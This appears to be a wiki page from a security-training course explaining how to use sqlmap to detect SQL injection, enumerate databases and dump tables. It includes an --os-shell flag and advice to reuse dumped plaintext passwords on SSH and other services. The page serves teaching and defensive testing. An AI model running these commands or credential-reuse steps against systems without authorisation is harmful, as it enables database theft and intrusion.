# sqlmap

Automated SQL injection detection and exploitation tool. Given a URL and injectable parameter, sqlmap will identify the injection type, extract the database schema, and dump data — handling everything from error-based to slow time-based blind injection automatically.

> Only use against systems you are authorised to test. See **[Safety & Ethics](Getting-Started/Safety-and-Ethics)**.

---

## Core workflow — three passes

### Pass 1 — Confirm injection and list databases

```bash
sqlmap -u "http://<target>/login.php" --forms --batch --dbs
```

| Flag | What it does |
|------|-------------|
| `-u` | Target URL |
| `--forms` | Auto-detect and test all form fields on the page |
| `--batch` | Accept all prompts non-interactively (no keyboard required) |
| `--dbs` | Enumerate all accessible databases |

sqlmap identifies the **vulnerable parameter** and the **injection type** (often time-based blind against MySQL).

### Pass 2 — List tables in a specific database

```bash
sqlmap -u "http://<target>/login.php" --forms --batch \
       -D <database> --tables
```

### Pass 3 — Dump a specific table

```bash
sqlmap -u "http://<target>/login.php" --forms --batch \
       -D <database> -T <table> --dump
```

---

## Injection types sqlmap handles

| Type | Speed | Notes |
|------|-------|-------|
| Error-based | Fast | Requires error messages in response |
| Union-based | Fast | Requires predictable column count/types |
| Boolean-blind | Medium | Page change reveals one bit |
| Time-based blind | **Slow** | Each bit costs a `SLEEP()` round-trip — expect minutes per table |
| Out-of-band | Fast | Requires DB server outbound network access |

> **Time-based blind is slow by design.** sqlmap serialises each test and auto-disables multi-threading for this type. A small credentials table may take several minutes. Do not interrupt — let it finish.

---

## Useful additional flags

```bash
sqlmap ... --level 5 --risk 3      # increase test depth and aggressiveness
sqlmap ... -p <param>              # test a specific parameter only
sqlmap ... --cookie "session=..."  # inject through a cookie
sqlmap ... --os-shell              # attempt to get an OS shell (if DB allows)
sqlmap ... --technique=T           # force time-based only
sqlmap ... --threads 4             # parallel threads (not for time-based)
```

---

## What to look for in output

- **Vulnerable parameter** — the form field sqlmap found injectable.
- **Injection type** — guides how long extraction will take.
- **Plaintext passwords** — a common misconfiguration; if you find them, attempt reuse on SSH and other services.
- **Matching account names** — an account whose username matches the target hostname often reuses that password for OS login.

---

## Security use

- **Attacker:** enumerate and dump a database in minutes without writing SQL manually.
- **Defender:** run sqlmap against your own web app before attackers do. Any vulnerable parameter it finds should be fixed with **parameterised queries** immediately.

---

## See also

- **[Concepts/SQL-Injection](Concepts/SQL-Injection)** — how SQLi works
- **[Labs/Lab-03-Web-SQLi-and-Reverse-Shell](Labs/Lab-03-Web-SQLi-and-Reverse-Shell)** — full walkthrough
- **[Concepts/Lateral-Movement](Concepts/Lateral-Movement)** — credential reuse after a dump
